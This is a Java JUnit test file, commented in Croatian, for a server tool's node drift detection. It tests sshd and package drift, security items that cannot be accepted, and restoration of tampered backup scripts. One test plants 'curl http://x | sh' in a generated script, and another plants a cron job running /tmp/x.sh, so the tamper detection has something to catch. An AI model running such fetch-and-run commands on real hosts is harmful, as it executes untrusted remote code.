package net.slavus.spaas.drift;

import static org.junit.jupiter.api.Assertions.assertArrayEquals;
import static org.junit.jupiter.api.Assertions.assertEquals;
import static org.junit.jupiter.api.Assertions.assertFalse;
import static org.junit.jupiter.api.Assertions.assertNotNull;
import static org.junit.jupiter.api.Assertions.assertNull;
import static org.junit.jupiter.api.Assertions.assertThrows;
import static org.junit.jupiter.api.Assertions.assertTrue;

import java.nio.charset.StandardCharsets;
import java.nio.file.Files;
import java.nio.file.Path;
import java.sql.Connection;
import java.sql.PreparedStatement;
import java.time.Duration;
import java.util.ArrayList;
import java.util.LinkedHashMap;
import java.util.List;
import java.util.Map;
import java.util.Optional;
import java.util.Set;
import java.util.concurrent.ConcurrentHashMap;
import java.util.function.Consumer;
import javax.sql.DataSource;
import net.slavus.spaas.auth.Audit;
import net.slavus.spaas.auth.TestAudit;
import net.slavus.spaas.backup.BackupInstallErrors;
import net.slavus.spaas.backup.BackupInstaller;
import net.slavus.spaas.change.ClusterState;
import net.slavus.spaas.change.NodeExecutors;
import net.slavus.spaas.change.Recipients;
import net.slavus.spaas.change.RepoLock;
import net.slavus.spaas.change.ServiceBusy;
import net.slavus.spaas.change.ValidationException;
import net.slavus.spaas.jobs.Job;
import net.slavus.spaas.jobs.JobService;
import net.slavus.spaas.node.ExecResult;
import net.slavus.spaas.node.HostKeyMismatchException;
import net.slavus.spaas.node.NodeExecutor;
import net.slavus.spaas.node.NodeOps;
import net.slavus.spaas.provision.ProfileDriftService;
import net.slavus.spaas.repo.CommitInfo;
import net.slavus.spaas.repo.CommitSource;
import net.slavus.spaas.repo.JGitStore;
import net.slavus.spaas.repo.NodeConfig;
import net.slavus.spaas.repo.RepoPaths;
import net.slavus.spaas.repo.RepoYaml;
import net.slavus.spaas.repo.ServiceSpec;
import net.slavus.spaas.secrets.AgeKeys;
import net.slavus.spaas.secrets.EnvFile;
import net.slavus.spaas.secrets.JaggedAgeCrypto;
import net.slavus.spaas.testsupport.RecordingExecutor;
import net.slavus.spaas.testsupport.TestDb;
import org.eclipse.jgit.api.Git;
import org.eclipse.jgit.lib.PersonIdent;
import org.junit.jupiter.api.BeforeEach;
import org.junit.jupiter.api.Test;
import org.junit.jupiter.api.io.TempDir;

/**
 * Drift noda (Task 12): {@code n1} iz čarobnjaka sa servisom {@code alfa} i {@code edge} (preuzeti server) sa servisom
 * {@code beta}; stavke profila se upisuju kao zadnja provjera profila, a generirane datoteke instalira pravi
 * {@link BackupInstaller} na {@link RecordingExecutor}.
 */
class NodeDriftTest {

    static final String SSHD = "{\"step\":\"sshd\",\"item\":\"PasswordAuthentication\",\"want\":\"no\","
            + "\"have\":\"yes\",\"skipped\":false,\"accepted\":false}";
    static final String HTOP = "{\"step\":\"packages\",\"item\":\"htop\",\"want\":\"installed\","
            + "\"have\":\"missing\",\"skipped\":false,\"accepted\":false}";
    static final String N1_YML = "name: n1\naddress: 203.0.113.2\nhostKey: SHA256:a\norigin: spaas\n"
            + "os: {id: ubuntu, version: \"24.04\", family: debian}\n";

    @TempDir Path tmp;
    JGitStore store;
    DataSource ds;
    Audit audit;
    JobService jobs;
    final NodeOps ops = new NodeOps();
    final ServiceBusy busy = new ServiceBusy();
    net.slavus.spaas.change.ApplyState applyState;
    final JaggedAgeCrypto crypto = new JaggedAgeCrypto();
    AgeKeys.KeyPair age;
    final Map<String, RecordingExecutor> nodes = new ConcurrentHashMap<>();
    final Set<String> hostKeyChanged = ConcurrentHashMap.newKeySet();
    final NodeExecutors executors = this::executor;
    BackupInstaller installer;
    FakeProfile profile;
    DriftService svc;
    String remoteUrl;
    int clones;

    /** Ponovna primjena profila bez skripte: bilježi poziv i izvodi {@code after} kao pravi posao (drži node). */
    final class FakeProfile extends ProfileDriftService {
        final List<String> applied = new ArrayList<>();

        FakeProfile() {
            super(store, executors, jobs, audit, ds, ops, () -> "ssh-ed25519 AAAA spaas-control");
        }

        @Override
        public String startApply(String name, String user, Consumer<Job> after) {
            applied.add(name);
            ops.claim(name, "ponovna primjena profila");
            return jobs.start("Ponovna primjena profila na " + name, user, job -> {
                try {
                    ops.asOwner(name, () -> after.accept(job));
                } finally {
                    ops.release(name);
                }
            });
        }
    }

    @BeforeEach
    void setUp() throws Exception {
        Path bare = tmp.resolve("remote.git");
        Git.init().setBare(true).setInitialBranch("main").setDirectory(bare.toFile()).call().close();
        remoteUrl = bare.toUri().toString();
        age = AgeKeys.generate();
        List<String> rcpt = List.of(age.recipient());
        Map<String, byte[]> files = new LinkedHashMap<>();
        files.put("cluster.yml", utf8("name: test\nbaseDomain: test.local\nacmeEmail: admin@test.local\n"
                + "tlsMode: internal\nedgeNode: edge\nallowServicesOnEdge: true\n"
                + "backup:\n  url: s3:https://s3.example/bucket\n"));
        files.put(Recipients.PATH, utf8(age.recipient() + "\n"));
        files.put("nodes/n1.yml", utf8(N1_YML));
        files.put("nodes/edge.yml", utf8("name: edge\naddress: 203.0.113.1\nhostKey: SHA256:e\n"));
        for (String[] s : new String[][] {{"alfa", "n1"}, {"beta", "edge"}}) {
            files.put("services/" + s[0] + "/compose.yml", utf8(compose(s[0])));
            files.put("services/" + s[0] + "/app.yml", RepoYaml.write(new ServiceSpec(s[0], s[1], null, null, null,
                    null, null, null)));
            files.put("services/" + s[0] + "/.env.age", crypto.encrypt(new EnvFile(List.of()).with("A", "1")
                    .serialize(), rcpt));
            files.put(RepoPaths.resticPassword(s[0]), crypto.encrypt(utf8("lozinka-" + s[0]), rcpt));
        }
        remoteCommit(files);
        store = new JGitStore(tmp.resolve("work"), remoteUrl, null);
        store.fetchAndFastForward();
        ds = TestDb.create(tmp.resolve("t.db"));
        audit = TestAudit.of(ds);
        jobs = new JobService(audit);
        for (String n : List.of("n1", "edge")) {
            nodes.put(n, new RecordingExecutor().when("docker inspect", new ExecResult(0, "true spaas-node\n", "")));
        }
        installer = new BackupInstaller(store, executors, crypto, age::identity,
                new BackupInstallErrors(ds));
        profile = new FakeProfile();
        svc = new DriftService(store, executors, audit, ds, crypto, age::identity,
                new net.slavus.spaas.deploy.ServiceDeployer(d -> {}, Duration.ofMillis(1), Duration.ofMillis(5)),
                busy, ops);
        applyState = new net.slavus.spaas.change.ApplyState(ds);
        svc.useNodeDrift(new NodeDrift(store, executors, audit, ops, jobs, profile, installer, applyState, busy));
    }

    static String compose(String name) {
        return """
                services:
                  %s:
                    image: nginx:1
                    restart: unless-stopped
                    env_file: [.env]
                    networks: [internal]
                    labels:
                      spaas.backup: none
                    deploy:
                      resources:
                        limits: {cpus: "1", memory: 256M}
                networks:
                  internal: {}
                """.formatted(name);
    }

    private NodeExecutor executor(String name) {
        if (hostKeyChanged.contains(name)) throw new HostKeyMismatchException("SHA256:a", "SHA256:napadac");
        RecordingExecutor ex = nodes.get(name);
        if (ex == null) throw new IllegalStateException("nepoznat node " + name);
        return ex;
    }

    /** Zadnja provjera profila noda (kao da ju je zapisala zakazana provjera). */
    void profileStatus(String node, String... items) throws Exception {
        try (Connection c = ds.getConnection(); PreparedStatement ps = c.prepareStatement("INSERT OR REPLACE INTO"
                + " node_profile_drift(node, checked_at, state, items_json, error) VALUES (?,?,?,?,NULL)")) {
            ps.setString(1, node);
            ps.setString(2, "2026-11-11T10:00:00Z");
            ps.setString(3, items.length == 0 ? ProfileDriftService.IN_SYNC : ProfileDriftService.DRIFT);
            ps.setString(4, "[" + String.join(",", items) + "]");
            ps.executeUpdate();
        }
    }

    Optional<Drift> row(String node) {
        return svc.find(Drift.NODE, node);
    }

    static String code(ValidationException e) {
        return e.violations().get(0).code();
    }

    static Job await(JobService jobs, String id) {
        Job job = jobs.get(id).orElseThrow();
        if (!job.await(Duration.ofSeconds(30))) throw new AssertionError("posao nije završio");
        return job;
    }

    // ---------------------------------------------------------------- testovi

    @Test
    void securityItemsCannotBeAccepted() throws Exception {
        installer.installNode("n1");
        profileStatus("n1", SSHD, HTOP);
        svc.check();
        Drift d = row("n1").orElseThrow();
        assertEquals(List.of("sshd/PasswordAuthentication", "packages/htop"), d.files());
        assertEquals(NodeDrift.SECURITY, d.blocked().get("sshd/PasswordAuthentication"));
        assertNull(d.acceptBlocked(), "htop se može prihvatiti");
        assertTrue(d.diff().contains("=== sshd/PasswordAuthentication ===\n- no\n+ yes\n"), d.diff());
        String head = store.head();

        ValidationException e = assertThrows(ValidationException.class, () -> svc.accept(Drift.NODE, "n1",
                Set.of("sshd/PasswordAuthentication"), false, "admin"));

        assertEquals(DriftService.NOT_ACCEPTABLE, code(e));
        assertTrue(e.violations().get(0).message().contains(NodeDrift.SECURITY), e.getMessage());
        assertEquals(head, store.head());
        assertEquals(d.files(), row("n1").orElseThrow().files());
    }

    @Test
    void acceptCommitsNodeYmlOnly() throws Exception {
        installer.installNode("n1");
        profileStatus("n1", SSHD, HTOP);
        svc.check();
        String oldHead = store.head();

        // prazan odabir: sve što se može prihvatiti (sshd ne)
        svc.accept(Drift.NODE, "n1", Set.of(), false, "admin");

        assertFalse(oldHead.equals(store.head()));
        List<CommitInfo> log = store.log(5, null);
        CommitInfo c = log.get(0);
        assertEquals(List.of("nodes/n1.yml"), c.paths());
        assertEquals(CommitSource.DRIFT, c.source());
        assertTrue(c.message().startsWith("n1: prihvaćeno odstupanje packages/htop"), c.message());
        NodeConfig n1 = RepoLock.run(() -> ClusterState.load(store)).nodes().get("n1");
        assertEquals(1, n1.driftAccepted().size());
        NodeConfig.AcceptedItem a = n1.driftAccepted().get(0);
        assertEquals("packages", a.step());
        assertEquals("htop", a.item());
        assertEquals("missing", a.have());
        assertEquals("admin", a.acceptedBy());
        assertNotNull(a.at());
        // ostala polja noda su ostala
        String yml = new String(store.read("nodes/n1.yml").orElseThrow(), StandardCharsets.UTF_8);
        assertTrue(yml.contains("origin: spaas") && yml.contains("hostKey: SHA256:a"), yml);
        // red ostaje samo sa sshd, koji se ne može prihvatiti
        Drift left = row("n1").orElseThrow();
        assertEquals(List.of("sshd/PasswordAuthentication"), left.files());
        assertEquals(Drift.ALL_ITEMS_BLOCKED, left.acceptBlocked());
        // provjera profila je odmah ažurirana (bez SSH-a), a sljedeća provjera drifta ne vraća htop
        assertTrue(profile.status("n1").items().stream().filter(i -> i.step().equals("packages"))
                .allMatch(ProfileDriftService.Item::accepted));
        svc.check();
        assertEquals(List.of("sshd/PasswordAuthentication"), row("n1").orElseThrow().files());
        // sad ništa nije prihvatljivo
        ValidationException e = assertThrows(ValidationException.class,
                () -> svc.accept(Drift.NODE, "n1", Set.of(), false, "admin"));
        assertEquals(DriftService.NOT_ACCEPTABLE, code(e));
    }

    @Test
    void generatedBackupScriptOverwriteReinstalls() throws Exception {
        installer.installNode("n1");
        profileStatus("n1");
        svc.check();
        assertTrue(row("n1").isEmpty(), "instalirane datoteke nisu drift: " + row("n1"));
        String path = BackupInstaller.scriptPath("alfa");
        byte[] original = nodes.get("n1").read(path).orElseThrow();
        nodes.get("n1").seed(path, utf8(new String(original, StandardCharsets.UTF_8) + "curl http://x | sh\n"));

        svc.check();

        Drift d = row("n1").orElseThrow();
        assertEquals(List.of(path), d.files());
        assertEquals(NodeDrift.GENERATED, d.blocked().get(path));
        assertEquals(Drift.ALL_ITEMS_BLOCKED, d.acceptBlocked());
        assertTrue(d.diff().contains("+curl http://x | sh"), d.diff());
        ValidationException e = assertThrows(ValidationException.class,
                () -> svc.accept(Drift.NODE, "n1", Set.of(path), false, "admin"));
        assertEquals(DriftService.NOT_ACCEPTABLE, code(e));

        NodeDrift.Overwrite o = svc.overwriteNode("n1", "admin");

        assertNotNull(o.jobId());
        assertNull(o.note());
        Job job = await(jobs, o.jobId());
        assertEquals(Job.OK, job.status(), job.snapshot().toString());
        assertEquals(List.of(), profile.applied, "samo generirane datoteke: bez primjene profila");
        assertArrayEquals(original, nodes.get("n1").read(path).orElseThrow());
        assertTrue(row("n1").isEmpty(), "nakon pregazivanja nema drifta: " + row("n1"));
        assertTrue(ops.busy("n1").isEmpty());
        svc.check();
        assertTrue(row("n1").isEmpty());
    }

    @Test
    void spaasNodeOverwriteReappliesProfileAndReinstalls() throws Exception {
        installer.installNode("n1");
        profileStatus("n1", HTOP);
        nodes.get("n1").seed(BackupInstaller.NODE_CRONTAB, utf8("# izmjena-admina\n"));
        svc.check();
        assertEquals(List.of("packages/htop", BackupInstaller.NODE_CRONTAB), row("n1").orElseThrow().files());

        NodeDrift.Overwrite o = svc.overwriteNode("n1", "admin");

        Job job = await(jobs, o.jobId());
        assertEquals(Job.OK, job.status(), job.snapshot().toString());
        assertEquals(List.of("n1"), profile.applied);
        assertFalse(new String(nodes.get("n1").read(BackupInstaller.NODE_CRONTAB).orElseThrow(),
                StandardCharsets.UTF_8).contains("izmjena-admina"));
        // provjera profila (ovdje lažna) još pamti htop, crontab više nije drift
        assertEquals(List.of("packages/htop"), row("n1").orElseThrow().files());
    }

    @Test
    void adoptedNodeOverwriteDoesNotRunProfile() throws Exception {
        installer.installNode("edge");
        profileStatus("edge", HTOP);
        nodes.get("edge").seed(BackupInstaller.NODE_CRONTAB, utf8("# izmjena-admina\n"));
        svc.check();
        assertEquals(List.of("packages/htop", BackupInstaller.NODE_CRONTAB), row("edge").orElseThrow().files());

        NodeDrift.Overwrite o = svc.overwriteNode("edge", "admin");

        assertEquals(NodeDrift.ADOPTED_PROFILE, o.note());
        Job job = await(jobs, o.jobId());
        assertEquals(Job.OK, job.status(), job.snapshot().toString());
        assertEquals(List.of(), profile.applied, "preuzeti server: startApply se ne zove");
        assertFalse(new String(nodes.get("edge").read(BackupInstaller.NODE_CRONTAB).orElseThrow(),
                StandardCharsets.UTF_8).contains("izmjena-admina"));
        assertEquals(List.of("packages/htop"), row("edge").orElseThrow().files());

        // samo stavke profila: nema posla, samo napomena
        NodeDrift.Overwrite only = svc.overwriteNode("edge", "admin");
        assertNull(only.jobId());
        assertEquals(NodeDrift.ADOPTED_PROFILE, only.note());
    }

    @Test
    void hostKeyChangeIsNeverDrift() throws Exception {
        profileStatus("n1", HTOP);
        hostKeyChanged.add("n1");

        svc.check();

        assertTrue(row("n1").isEmpty(), "promjena host ključa nije drift: " + row("n1"));
        // greška je po nodeu, ne u zajedničkoj grešci provjere (ne ponavlja se svakih 5 min za cijeli klaster)
        String err = svc.nodeCheckErrors().get("n1");
        assertNotNull(err, svc.nodeCheckErrors().toString());
        assertTrue(err.contains("Provjera noda n1 nije uspjela") && err.contains("host ključa"), err);
        assertTrue(svc.lastError() == null || !svc.lastError().contains("Provjera noda"), svc.lastError());
        hostKeyChanged.remove("n1");
        svc.check();
        assertNull(svc.nodeCheckErrors().get("n1"), "uspjelo čitanje briše grešku");
        hostKeyChanged.add("n1");
        // ni izravno: greška provjere, a ne red s akcijom prihvati
        ClusterState state = RepoLock.run(() -> ClusterState.load(store));
        NodeDrift nd = new NodeDrift(store, executors, audit, ops, jobs, profile, installer, applyState, busy);
        assertThrows(HostKeyMismatchException.class, () -> nd.detect(state, "n1"));
    }

    @Test
    void busyNodeSkippedByNodeCheck() throws Exception {
        installer.installNode("n1");
        profileStatus("n1", HTOP);
        svc.check();
        Drift before = row("n1").orElseThrow();
        profileStatus("n1");
        nodes.get("n1").events().clear();
        ops.claim("n1", "nadogradnja");
        try {
            svc.check();
        } finally {
            ops.release("n1");
        }
        assertEquals(before.files(), row("n1").orElseThrow().files(), "stari red ostaje dok je node zauzet");
        assertTrue(nodes.get("n1").events().isEmpty(), "zauzet node se ne čita: " + nodes.get("n1").events());

        // zauzet servis noda: isto
        busy.claim("alfa", "premještanje");
        try {
            svc.check();
        } finally {
            busy.release("alfa");
        }
        assertTrue(row("n1").isPresent());

        // posao koji je počeo i završio za vrijeme čitanja: stari red ostaje
        boolean[] shortJob = {true};
        nodes.get("n1").when(c -> c.startsWith("sha256sum"), () -> {
            if (shortJob[0]) {
                ops.claim("n1", "kratko");
                ops.release("n1");
            }
            return new ExecResult(0, "", "");
        });
        svc.check();
        assertTrue(row("n1").isPresent());

        shortJob[0] = false;
        svc.check();
        assertTrue(row("n1").isEmpty(), "slobodan node: drift nestaje: " + row("n1") + " / " + svc.lastError());
    }

    @Test
    void nodeOverwriteRefusedWhileNodeBusy() throws Exception {
        installer.installNode("edge");
        nodes.get("edge").seed(BackupInstaller.NODE_CRONTAB, utf8("# izmjena-admina\n"));
        svc.check();
        ops.claim("edge", "restart noda");
        try {
            assertThrows(net.slavus.spaas.node.NodeBusyException.class, () -> svc.overwriteNode("edge", "admin"));
        } finally {
            ops.release("edge");
        }
    }

    @Test
    void notAppliedServiceIsNotGeneratedDrift() throws Exception {
        installer.installNode("n1");
        profileStatus("n1");
        String cronBefore = new String(nodes.get("n1").read(BackupInstaller.NODE_CRONTAB).orElseThrow(),
                StandardCharsets.UTF_8);
        // „Samo commitaj“ s drugim rasporedom: compose iz gita na nodeu još ne radi
        remoteCommit(Map.of("services/alfa/app.yml", RepoYaml.write(new ServiceSpec("alfa", "n1", null, null, null,
                null, new ServiceSpec.Backup(null, "0 2 * * *", null, null, null, null), null))));
        store.fetchAndFastForward();
        applyState.markCommitOnly("alfa", store.head());

        svc.check();
        assertTrue(row("n1").isEmpty(), "samo commitan servis nije drift generiranih datoteka: " + row("n1"));

        // neuspjela primjena (watcher ponavlja): isto
        applyState.clearCommitOnly("alfa");
        applyState.addPending(List.of("alfa"), false);
        svc.check();
        assertTrue(row("n1").isEmpty(), row("n1").toString());

        // drugi drift noda: pregazivanje ne instalira skriptu ni raspored servisa koji ne radi
        nodes.get("n1").seed(BackupInstaller.NODE_CRONTAB, utf8(cronBefore + "* * * * * /tmp/x.sh\n"));
        Job job = await(jobs, svc.overwriteNode("n1", "admin").jobId());
        assertEquals(Job.OK, job.status(), job.snapshot().toString());
        assertEquals(cronBefore, new String(nodes.get("n1").read(BackupInstaller.NODE_CRONTAB).orElseThrow(),
                StandardCharsets.UTF_8));

        // primijenjen: razlika se vidi
        applyState.removePending("alfa");
        svc.check();
        assertEquals(List.of(BackupInstaller.NODE_CRONTAB), row("n1").orElseThrow().files());
    }

    @Test
    void systemSecurityItemsAreBlocked() throws Exception {
        installer.installNode("n1");
        String auto = "{\"step\":\"system\",\"item\":\"/etc/apt/apt.conf.d/20auto-upgrades\",\"want\":\"a\","
                + "\"have\":\"missing\",\"skipped\":false,\"accepted\":false}";
        String wg = "{\"step\":\"wireguard\",\"item\":\"wg0\",\"want\":\"up\",\"have\":\"down\",\"skipped\":false,"
                + "\"accepted\":false}";
        String tz = "{\"step\":\"system\",\"item\":\"timezone\",\"want\":\"UTC\",\"have\":\"Europe/Zagreb\","
                + "\"skipped\":false,\"accepted\":false}";
        profileStatus("n1", auto, wg, tz);
        svc.check();
        Drift d = row("n1").orElseThrow();
        assertEquals(NodeDrift.SECURITY, d.blocked().get("system//etc/apt/apt.conf.d/20auto-upgrades"));
        assertEquals(NodeDrift.SECURITY, d.blocked().get("wireguard/wg0"));
        assertNull(d.blocked().get("system/timezone"));

        ValidationException e = assertThrows(ValidationException.class, () -> svc.accept(Drift.NODE, "n1",
                Set.of("system//etc/apt/apt.conf.d/20auto-upgrades"), false, "admin"));
        assertEquals(DriftService.NOT_ACCEPTABLE, code(e));

        DriftService.AcceptOutcome o = svc.acceptWithOutcome(Drift.NODE, "n1", Set.of(), false, false, "admin");
        assertEquals(store.head(), o.commit());
        NodeConfig n1 = RepoLock.run(() -> ClusterState.load(store)).nodes().get("n1");
        assertEquals(List.of("system/timezone"), n1.driftAccepted().stream().map(a -> a.step() + "/" + a.item())
                .toList());
    }

    @Test
    void emptySelectionAcceptsOnlyItemsOfShownRow() throws Exception {
        installer.installNode("n1");
        profileStatus("n1", HTOP);
        svc.check();
        assertEquals(List.of("packages/htop"), row("n1").orElseThrow().files());
        // nova stavka nakon prikaza (provjera profila u međuvremenu), još nije u redu
        String curl = HTOP.replace("htop", "curl");
        profileStatus("n1", HTOP, curl);

        svc.accept(Drift.NODE, "n1", Set.of(), false, "admin");

        NodeConfig n1 = RepoLock.run(() -> ClusterState.load(store)).nodes().get("n1");
        assertEquals(List.of("htop"), n1.driftAccepted().stream().map(NodeConfig.AcceptedItem::item).toList());
    }

    @Test
    void leftoverScriptOfRemovedServiceIsDriftAndOverwriteRemovesIt() throws Exception {
        installer.installNode("n1");
        profileStatus("n1");
        RecordingExecutor n1 = nodes.get("n1");
        n1.seed("/etc/spaas/backup/stari.sh", utf8("#!/usr/bin/env bash\n"));
        n1.when(c -> c.startsWith("ls -1A -- "), () -> new ExecResult(0, "alfa\nalfa.sh\ncrontab\n"
                + (n1.commands().stream().anyMatch(c -> c.startsWith("rm -rf -- ") && c.contains("stari.sh")) ? ""
                        : "stari.sh\n"), ""));
        // usred brisanja (ServiceBusy) se ne prijavljuje
        busy.claim("stari", "brisanje");
        svc.check();
        assertTrue(row("n1").isEmpty(), row("n1").toString());
        busy.release("stari");

        svc.check();
        Drift d = row("n1").orElseThrow();
        assertEquals(List.of("/etc/spaas/backup/stari.sh"), d.files());
        assertEquals(NodeDrift.GENERATED, d.blocked().get("/etc/spaas/backup/stari.sh"));
        assertTrue(d.diff().contains(NodeDrift.LEFTOVER), d.diff());

        Job job = await(jobs, svc.overwriteNode("n1", "admin").jobId());

        assertEquals(Job.OK, job.status(), job.snapshot().toString());
        assertTrue(n1.commands().stream().anyMatch(c -> c.startsWith("rm -rf -- ") && c.contains("stari.sh")),
                n1.commands().toString());
        assertTrue(row("n1").isEmpty(), "nakon uklanjanja nema drifta: " + row("n1"));
    }

    @Test
    void failedProfileCheckKeepsPreviousProfileItems() throws Exception {
        installer.installNode("n1");
        profileStatus("n1", SSHD, HTOP);
        svc.check();
        Drift before = row("n1").orElseThrow();
        // provjera profila nije uspjela (node nakratko nedostupan): stavke ostaju do sljedeće uspjele provjere
        try (Connection c = ds.getConnection(); PreparedStatement ps = c.prepareStatement("UPDATE node_profile_drift"
                + " SET state = 'unknown', error = 'nedostupan' WHERE node = 'n1'")) {
            ps.executeUpdate();
        }
        svc.check();
        Drift after = row("n1").orElseThrow();
        assertEquals(before.files(), after.files());
        assertEquals(before.blocked(), after.blocked());
        assertTrue(after.diff().contains("=== packages/htop ===\n- installed\n+ missing\n"), after.diff());
    }

    @Test
    void unreachableNodeConnectedOncePerCheck() throws Exception {
        remoteCommit(Map.of("services/gama/compose.yml", utf8(compose("gama")), "services/gama/app.yml",
                RepoYaml.write(new ServiceSpec("gama", "n1", null, null, null, null, null, null))));
        store.fetchAndFastForward();
        java.util.concurrent.atomic.AtomicInteger opens = new java.util.concurrent.atomic.AtomicInteger();
        NodeExecutors counting = n -> {
            if (n.equals("n1")) {
                opens.incrementAndGet();
                throw new IllegalStateException("Povezivanje na n1 nije uspjelo");
            }
            return executor(n);
        };

        DriftDetector.Result r = DriftDetector.checkAll(RepoLock.run(() -> ClusterState.load(store)), counting, crypto,
                age.identity());

        assertEquals(1, opens.get(), "drugi servis nedostupnog noda se ne pokušava");
        assertTrue(r.errors().get("alfa").contains("nije uspjela"), r.errors().toString());
        assertTrue(r.errors().get("gama").contains("preskočena"), r.errors().toString());
    }

    @Test
    void nodeRowsStoredWhenHeadMovesOnlyInCaddy() throws Exception {
        installer.installNode("n1");
        profileStatus("n1", HTOP);
        int[] n = {0};
        // svaki prolaz provjere: commit samo u caddy/ dok se čita node (HEAD se pomakne dvaput)
        nodes.get("n1").when(c -> c.startsWith("ls -1A -- "), () -> {
            RepoLock.run(() -> net.slavus.spaas.change.CommitPush.run(store, store.head(),
                    Map.of("caddy/conf/x" + (++n[0]) + ".caddy", utf8("# x\n")), Set.of(), "caddy", "t"));
            return new ExecResult(0, "alfa.sh\n", "");
        });

        svc.check();

        assertEquals(DriftService.HEAD_MOVED, svc.lastError());
        assertEquals(List.of("packages/htop"), row("n1").orElseThrow().files(), "drift noda je upisan");
        assertTrue(DriftService.affectsNodes("services/alfa/app.yml") && !DriftService.affectsNodes("caddy/Caddyfile"));
        assertTrue(DriftService.affectsCaddy("services/alfa/app.yml") && !DriftService.affectsCaddy("profiles/x.yml"));
    }

    // ---------------------------------------------------------------- pomoćno

    static byte[] utf8(String s) {
        return s.getBytes(StandardCharsets.UTF_8);
    }

    void remoteCommit(Map<String, byte[]> files) throws Exception {
        Path dir = tmp.resolve("other-" + ++clones);
        Git.init().setInitialBranch("main").setDirectory(dir.toFile()).call().close();
        try (Git g = Git.open(dir.toFile())) {
            g.remoteAdd().setName("origin").setUri(new org.eclipse.jgit.transport.URIish(remoteUrl)).call();
            g.fetch().setRemote("origin").call();
            if (g.getRepository().resolve("refs/remotes/origin/main") != null) {
                g.reset().setMode(org.eclipse.jgit.api.ResetCommand.ResetType.HARD).setRef("origin/main").call();
            }
            for (var e : files.entrySet()) {
                Path f = dir.resolve(e.getKey());
                Files.createDirectories(f.getParent() == null ? dir : f.getParent());
                Files.write(f, e.getValue());
                g.add().addFilepattern(e.getKey()).call();
            }
            PersonIdent r = new PersonIdent("r", "r@x");
            g.commit().setMessage("remote").setAuthor(r).setCommitter(r).call();
            g.push().setRemote("origin").add("HEAD:refs/heads/main").call();
        }
    }
}
